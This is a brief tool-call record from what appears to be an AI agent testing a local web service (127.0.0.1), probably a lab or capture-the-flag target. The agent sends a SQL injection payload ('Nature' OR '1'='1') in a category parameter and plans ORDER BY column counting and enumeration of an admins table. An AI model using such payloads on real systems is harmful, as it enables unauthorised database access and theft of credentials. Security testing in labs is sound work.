# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5ms, 返回全部10篇帖子则注入完全确认，随后测ORDER BY定列数","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' OR '1'='1","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32867/"},"identifier":"category_or_true_verify","next_movements":[{"id":"category_bool_false_control","op":"done"},{"id":"enum_admins_structure","op":"doing"}]}
```

